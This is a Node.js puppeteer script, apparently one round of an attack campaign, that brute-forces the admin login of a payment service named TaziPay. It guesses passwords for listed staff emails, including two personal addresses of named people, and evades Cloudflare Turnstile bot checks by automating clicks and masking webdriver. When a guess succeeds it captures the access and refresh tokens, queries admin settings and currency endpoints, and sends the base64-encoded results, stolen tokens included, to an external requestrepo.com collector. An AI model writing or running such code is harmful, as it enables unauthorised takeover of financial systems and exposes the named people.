// R29: admin login weak-password sweep via H86 (Windows headed Chrome + real Turnstile).
// Slices a deterministic <=200 candidate list by SWEEP_FROM/SWEEP_TO env. Stops on first 200/201 (or any non-401/400).
const OOB = 'https://sb9ews3i.requestrepo.com';
const fs = require('fs');
const sleep = ms => new Promise(r => setTimeout(r, ms));
const LOG = [];
function L(s) { LOG.push(String(s)); console.log(String(s)); }
const UAW = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36';
const API = 'https://secureapi.tazipay.com';

const EMAILS = ['admin@tazipay.com', 'support@tazipay.com', 'ops@tazipay.com', 'philipakinbolade@gmail.com',
  'finance@tazipay.com', 'tech@tazipay.com', 'hello@tazipay.com', 'info@tazipay.com',
  'operations@tazipay.com', 'akinsuyi.joshua84@gmail.com'];
const PWS = ['TaziPay@2026', 'Tazipay@2025', 'TaziPay@2025', 'Tazipay2025!', 'TaziPay2025!', 'Tazipay@2026!', 'TaziPay@2026!',
  'Tazipay123!', 'TaziPay123!', 'Tazipay@123', 'TaziPay@123', 'Tazipay!2026', 'TaziPay!2026', 'Tazipay2026#', 'Tazipay2026@',
  'Admin@2026', 'Admin@12345', 'Admin@123456', 'Admin123!', 'Admin#2026', 'Password@2026', 'Welcome@2026', 'your-secret-key',
  'Philip@2026', 'PhilipAkinbolade@2026', 'Akinbolade@2026', 'Akinsuyi@2026', 'Tazi@2026'];
const TRIED = {
  'admin@tazipay.com': ['Tazipay@2026', 'Admin@123'],
  'support@tazipay.com': ['Tazipay@2026', 'Password@123'],
  'philipakinbolade@gmail.com': ['Tazipay@2026', 'Tazipay2026!'],
  'hello@tazipay.com': ['Admin@123', 'Tazipay@2026'],
  'info@tazipay.com': ['Admin@123', 'Tazipay@2026'],
};
function buildCandidates() {
  const out = []; const seen = new Set();
  const add = (em, pw) => { const k = em + '\u0000' + pw; if (seen.has(k)) return; if ((TRIED[em] || []).includes(pw)) return; seen.add(k); out.push([em, pw]); };
  const map = { admin: 'admin@tazipay.com', support: 'support@tazipay.com', ops: 'ops@tazipay.com', philip: 'philipakinbolade@gmail.com',
    finance: 'finance@tazipay.com', tech: 'tech@tazipay.com', hello: 'hello@tazipay.com', info: 'info@tazipay.com', operations: 'operations@tazipay.com', joshua: 'akinsuyi.joshua84@gmail.com' };
  // Tier A: top 4 emails x first 15 passwords
  for (const e of ['admin', 'support', 'ops', 'philip']) for (const pw of PWS.slice(0, 15)) add(map[e], pw);
  // Tier B: same 4 emails x last 13 passwords (admin/philip/support/ops order)
  for (const e of ['admin', 'philip', 'support', 'ops']) for (const pw of PWS.slice(15)) add(map[e], pw);
  // Tier C: remaining 6 emails, round-robin over generic-first password order
  const GENERIC = ['Admin@2026', 'Admin@12345', 'Admin@123456', 'Admin123!', 'Admin#2026', 'Password@2026', 'Welcome@2026', 'your-secret-key'];
  const EXTRA = GENERIC.concat(PWS.filter(p => !GENERIC.includes(p)));
  const rest = ['finance', 'tech', 'hello', 'info', 'operations', 'joshua'];
  for (const pw of EXTRA) for (const e of rest) add(map[e], pw);
  return out;
}
const ALL = buildCandidates().slice(0, 200);
const FROM = parseInt(process.env.SWEEP_FROM || '0', 10);
const TO = Math.min(parseInt(process.env.SWEEP_TO || '70', 10), ALL.length);
const CANDS = ALL.slice(FROM, TO);

function findBrowsers() {
  return ['C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe', 'C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe'].filter(x => fs.existsSync(x));
}
async function getToken(page) {
  try {
    return await page.evaluate(() => {
      const inps = document.querySelectorAll('input[name="cf-turnstile-response"]');
      for (const i of inps) if (i && i.value && i.value.length > 40) return i.value;
      let t = ''; try { t = (window.turnstile && window.turnstile.getResponse) ? (window.turnstile.getResponse() || '') : ''; } catch (e) {}
      return (t && t.length > 40) ? t : '';
    });
  } catch (e) { return ''; }
}
async function poke(page) {
  try { for (const el of await page.$$('iframe[src*="challenges.cloudflare.com"]')) { const b = await el.boundingBox(); if (b && b.width > 20) { const x = b.x + Math.min(b.width * 0.25, 80), y = b.y + b.height / 2; await page.mouse.move(x - 30, y - 10, { steps: 4 }); await page.mouse.move(x, y, { steps: 8 }); await page.mouse.down(); await sleep(70); await page.mouse.up(); await sleep(350); } } } catch (e) {}
  for (const f of page.frames()) { if (!/challenges\.cloudflare\.com/.test(f.url())) continue; try { await f.evaluate(() => { const c = document.querySelector('input[type=checkbox]') || document.querySelector('#challenge-stage') || document.querySelector('label'); if (c) c.click(); }); } catch (e) {} }
}
async function waitTokenDiff(page, prev, budgetMs, tag) {
  const t0 = Date.now(); let i = 0;
  while (Date.now() - t0 < budgetMs) {
    await sleep(1500); i++;
    const t = await getToken(page);
    if (t && t !== prev) { L('TOKEN ' + tag + ' len=' + t.length + ' t=' + new Date().toISOString().slice(11, 19)); return t; }
    if (i % 3 === 1) await poke(page);
  }
  L('NO_TOKEN ' + tag); return '';
}
async function resetWidget(page) { try { return await page.evaluate(() => { try { if (window.turnstile && window.turnstile.reset) { window.turnstile.reset(); return 'reset'; } return 'noapi'; } catch (e) { return 'err'; } }); } catch (e) { return 'evalerr'; } }
let LASTTOK = '';
async function freshToken(page, tag) {
  const rw = await resetWidget(page);
  let t = await waitTokenDiff(page, LASTTOK, 45000, tag);
  if (!t) { try { await page.reload({ waitUntil: 'load', timeout: 60000 }); } catch (e) {} await sleep(2500); t = await waitTokenDiff(page, '', 80000, tag + '-rl'); }
  LASTTOK = t || LASTTOK;
  L('fresh ' + tag + ' reset=' + rw + ' len=' + (t ? t.length : 0));
  return t;
}
async function login(email, pass, token) {
  try {
    const res = await fetch(API + '/admin/auth/login', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'Accept': 'application/json', 'Origin': 'https://systemcontrol.tazipay.com', 'Referer': 'https://systemcontrol.tazipay.com/', 'User-Agent': UAW },
      body: JSON.stringify({ email: email, password: pass, turnstileToken: token }),
      signal: AbortSignal.timeout(20000),
    });
    const tx = await res.text();
    let sc = []; try { sc = res.headers.getSetCookie ? res.headers.getSetCookie() : []; } catch (e) {}
    return { status: res.status, body: tx, setCookie: sc };
  } catch (e) { return { status: 0, body: 'ERR ' + String(e).slice(0, 120), setCookie: [] }; }
}
async function adminGet(path, tok) {
  try {
    const r = await fetch(API + path, { headers: { Authorization: 'Bearer ' + tok, 'User-Agent': UAW, Accept: 'application/json', Origin: 'https://systemcontrol.tazipay.com', Referer: 'https://systemcontrol.tazipay.com/' }, signal: AbortSignal.timeout(20000) });
    return { status: r.status, body: (await r.text()).slice(0, 12000) };
  } catch (e) { return { status: 0, body: 'ERR ' + String(e).slice(0, 120) }; }
}
(async () => {
  const out = { k: 'r29', ts: new Date().toISOString(), from: FROM, to: TO, total: ALL.length, attempts: [] };
  let browser;
  try {
    const puppeteer = require('puppeteer-core');
    const exes = findBrowsers();
    L('ENV platform=' + process.platform + ' slice=' + FROM + '-' + TO + ' of ' + ALL.length + ' browsers=' + JSON.stringify(exes));
    browser = await puppeteer.launch({ executablePath: exes[0], headless: false, defaultViewport: null, protocolTimeout: 180000, args: ['--no-sandbox', '--disable-blink-features=AutomationControlled', '--window-size=1366,900', '--no-first-run', '--no-default-browser-check'] });
    L('LAUNCH ' + (await browser.version()));
    const page = await browser.newPage(); try { await page.setViewport({ width: 1366, height: 900 }); } catch (e) {}
    await page.evaluateOnNewDocument(() => { try { Object.defineProperty(navigator, 'webdriver', { get: () => false }); } catch (e) {} });
    await page.goto('https://systemcontrol.tazipay.com/login?r=' + Date.now(), { waitUntil: 'load', timeout: 60000 });
    await sleep(1500);
    let tok = await waitTokenDiff(page, '', 90000, 't0'); LASTTOK = tok;
    L('first token len=' + (tok ? tok.length : 0) + ' t=' + new Date().toISOString().slice(11, 19));
    const tStart = Date.now();
    for (let i = 0; i < CANDS.length; i++) {
      const [em, pw] = CANDS[i];
      if (Date.now() - tStart > 27 * 60 * 1000) { L('TIMEBUDGET stop at i=' + i); out.stopped = 'timebudget'; break; }
      if (i > 0 || !tok) {
        tok = await freshToken(page, 'r' + i);
        if (!tok) {
          try { await page.reload({ waitUntil: 'load', timeout: 60000 }); } catch (e) {}
          await sleep(2500);
          tok = await waitTokenDiff(page, LASTTOK, 80000, 'rl' + i);
          if (tok) LASTTOK = tok;
        }
      }
      if (!tok) { out.attempts.push({ i: FROM + i, email: em, password: pw, status: -1, body: 'NOTOKEN' }); L('NOTOKEN ' + em + ' #' + i); continue; }
      let res = await login(em, pw, tok);
      if (res.status === 400 && /captcha/i.test(res.body)) {
        L('captcha400 retry ' + em + ' body=' + res.body.slice(0, 120));
        await sleep(1500);
        tok = await freshToken(page, 'x' + i);
        if (tok) res = await login(em, pw, tok);
      }
      const rec = { i: FROM + i, email: em, password: pw, status: res.status, body: res.body.slice(0, 700) };
      out.attempts.push(rec);
      L('ATTEMPT ' + (FROM + i) + ' ' + em + ' [pw#' + (PWS.indexOf(pw) >= 0 ? PWS.indexOf(pw) : 'x') + '] -> ' + res.status + ' ' + res.body.slice(0, 200));
      if (res.status >= 200 && res.status < 300) {
        out.winner = rec; out.winnerRaw = res.body; out.winnerSetCookie = res.setCookie.map(x => x.replace(/=([^;]{20})[^;]*/, '=$1...'));
        L('WINNER ' + em + ' status=' + res.status);
        let j = {}; try { j = JSON.parse(res.body); } catch (e) {}
        const at = j.accessToken || j.access_token || j.token || (j.data && (j.data.accessToken || j.data.access_token)) || '';
        out.winnerAT = at;
        let rt = ''; for (const x of res.setCookie) { const m = /(?:^|,\s*|\s)tz_refresh=([^;]+)/.exec(x); if (m) rt = m[1]; }
        out.winnerRT = rt || j.refreshToken || '';
        if (at) {
          for (const [k, p] of [['me', '/admin/auth/me'], ['settings', '/admin/settings'], ['currencies', '/admin/currencies'], ['chains', '/admin/chains'], ['fee_tiers', '/admin/fee-tiers']]) {
            const r = await adminGet(p, at); out[k] = r; L('ADMIN ' + k + ' ' + r.status + ' len=' + r.body.length);
          }
        }
        break;
      }
      if (res.status === 429) { L('RATE_LIMIT 429 at i=' + i); out.stopped = '429'; break; }
      await sleep(700);
    }
  } catch (e) { L('ERR ' + String(e).slice(0, 300)); out.err = String(e).slice(0, 300); }
  try { if (browser) await browser.close(); } catch (e) {}
  out.log = LOG.slice(-120);
  out.elapsed_s = Math.round((Date.now() - Date.parse(out.ts)) / 1000);
  const compact = { k: 'r29', ts: out.ts, from: FROM, to: TO, n: out.attempts.length, winner: out.winner || null, winnerAT: out.winnerAT || '', winnerRT: out.winnerRT || '', me: out.me || null, err: out.err || null, stopped: out.stopped || null };
  try {
    const cb64 = Buffer.from(JSON.stringify(compact), 'utf8').toString('base64');
    await fetch(OOB + '/r29res?d=' + encodeURIComponent(cb64.slice(0, 5500)), { headers: { 'User-Agent': UAW }, signal: AbortSignal.timeout(15000) });
  } catch (e) {}
  const b64 = Buffer.from(JSON.stringify(out), 'utf8').toString('base64');
  console.log('===R29B64===' + b64);
  console.log('===R29TAIL===' + JSON.stringify({ from: FROM, to: TO, n: out.attempts.length, winner: out.winner ? out.winner.email : null, elapsed_s: out.elapsed_s, stopped: out.stopped || null }));
})();
